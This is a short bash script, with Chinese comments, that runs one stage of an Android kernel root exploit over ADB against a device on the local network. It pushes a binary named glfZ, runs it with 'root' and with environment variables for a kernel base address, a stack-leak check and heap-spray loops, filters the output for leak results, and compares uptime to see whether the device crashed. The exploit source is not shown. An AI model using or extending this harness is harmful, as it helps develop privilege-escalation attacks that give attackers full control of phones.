#!/bin/bash
# stage4：PARK 模式（不触发链）——只验 CLEAN_PS 的 bits/waiter/lk 实际值 + 设备应存活
ADB="adb -s 192.168.31.142:5555"; BIN=${BIN:-/data/deepseek_harness_projects/dsh-go-repos/tmp/root/bin/glf.p26}
ENVS="G12_TEXT_BASE=0xffffff8008080000 G12_LEAK_VERIFY=1 G12_W_TIMEOUT_MS=3000 G12_W_TIMEOUT_ABS=1 G12_RQ_DELAY_MS=50 G12_CLEAN_PS=1 G12_PS_NFDS=320 G12_PS_MARK=1 G12_MC_TASKREL=0x800 G12_NO_EXIT=1 G12_SPRAY_LOOP=3 G12_PARK_FOREVER=1 G12_MARK_SD=1"
wait_up(){ for i in $(seq 1 60); do timeout 8 $ADB connect 192.168.31.142:5555 >/dev/null 2>&1
  U=$(timeout 8 $ADB shell 'cut -d. -f1 /proc/uptime' 2>/dev/null|tr -d '\r'); [ -n "$U" ] && { echo "$U"; return 0; }; sleep 10; done; return 1; }
U0=$(wait_up) || { echo "no device"; exit 0; }
[ -f "$BIN" ] || { echo "BIN missing: $BIN"; exit 1; }
timeout 30 $ADB shell 'rm -f /sdcard/gl_marks.txt' >/dev/null 2>&1
timeout 90 $ADB push $BIN /data/local/tmp/glfZ >/dev/null 2>&1
echo "md5=$(timeout 20 $ADB shell 'md5sum /data/local/tmp/glfZ'|cut -d' ' -f1|tr -d '\r')"
timeout 120 $ADB shell "cd /data/local/tmp && $ENVS timeout 60 ./glfZ root" 2>&1|grep -aE "stack leak|stack-confirmed|ps bits|\[!\]" | head -6
U1=$(timeout 8 $ADB shell 'cut -d. -f1 /proc/uptime' 2>/dev/null|tr -d '\r')
M=$(timeout 12 $ADB shell 'cat /sdcard/gl_marks.txt 2>/dev/null' 2>/dev/null|tr -d '\r'|tr '\n' '|')
V="CRASH"; [ -n "$U1" ] && [ "$U1" -gt "$U0" ] 2>/dev/null && V="ALIVE"
echo "[stage4] $V  U0=$U0 U1=$U1"
echo "  marks: ${M:0:420}"
